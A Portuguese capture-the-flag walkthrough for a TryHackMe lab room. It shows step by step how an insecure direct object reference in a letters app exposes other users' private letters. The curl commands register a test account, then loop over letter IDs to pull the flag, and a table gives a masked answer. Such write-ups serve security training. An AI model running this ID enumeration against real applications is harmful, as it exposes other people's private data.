# Love Letter Locker

Este guia acompanha a sala [Love Letter Locker](https://tryhackme.com/room/lafb2026e2). O aplicativo permite que cada usuário crie cartas privadas. A falha está na rota que abre uma carta pelo seu número: ela entrega o conteúdo sem conferir se a carta pertence ao usuário autenticado.

Use uma máquina Kali conectada à VPN do TryHackMe ou a AttackBox. Inicie a **Lab Machine** e substitua o endereço abaixo pelo IP da sua instância. No laboratório usado para este guia, o aplicativo respondia na porta `5000`.

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -i "http://$TARGET:5000/"
```

## 1. Criar uma conta de teste

Abra a página `/register` e examine os nomes dos campos do formulário. São `username` e `password`. Escolha um usuário exclusivo para sua instância e uma senha de teste. Os comandos a seguir mantêm a sessão em um arquivo de cookies:

```bash
export USERNAME='usuario_de_teste'
export PASSWORD='senha_de_teste_com_6_ou_mais_caracteres'
export COOKIE="$(mktemp)"

curl -i -s -c "$COOKIE" \
  -d "username=$USERNAME" -d "password=$PASSWORD" \
  "http://$TARGET:5000/register"

curl -i -s -b "$COOKIE" -c "$COOKIE" \
  -d "username=$USERNAME" -d "password=$PASSWORD" \
  "http://$TARGET:5000/login"
```

O cadastro redireciona para `/login`; o login válido redireciona para `/letters`. Confira a lista de cartas:

```bash
curl -s -b "$COOKIE" "http://$TARGET:5000/letters"
```

A página informa a quantidade total de cartas do arquivo e dá a dica de que cada carta tem um número único. Se a sua conta estiver vazia, crie uma carta de teste para observar o endereço usado ao abri-la:

```bash
curl -i -s -b "$COOKIE" -c "$COOKIE" \
  -d 'title=Teste' -d 'body=Verificacao' \
  "http://$TARGET:5000/letters/new"

curl -s -b "$COOKIE" "http://$TARGET:5000/letters" | grep -oE '/letter/[0-9]+'
```

No teste, a nossa carta apareceu como `/letter/3`. Portanto, o número no caminho identifica a carta diretamente.

## 2. Testar o controle de acesso

Troque o ID da sua carta por um número anterior. Faça requisições autenticadas aos IDs próximos e procure o padrão de flag no conteúdo retornado:

```bash
for id in 1 2; do
  echo "Carta $id"
  curl -s -b "$COOKIE" "http://$TARGET:5000/letter/$id" |
    grep -E 'Letter #|THM\{'
done
```

Se o aplicativo exibir uma carta que não aparece na sua lista pessoal, o controle de acesso por objeto falhou. Na instância testada, `/letter/1` devolveu uma carta de outro usuário com a prova. Envie ao campo da sala somente o valor entre `THM{` e `}` encontrado no corpo da carta, incluindo as chaves.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{1_c...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
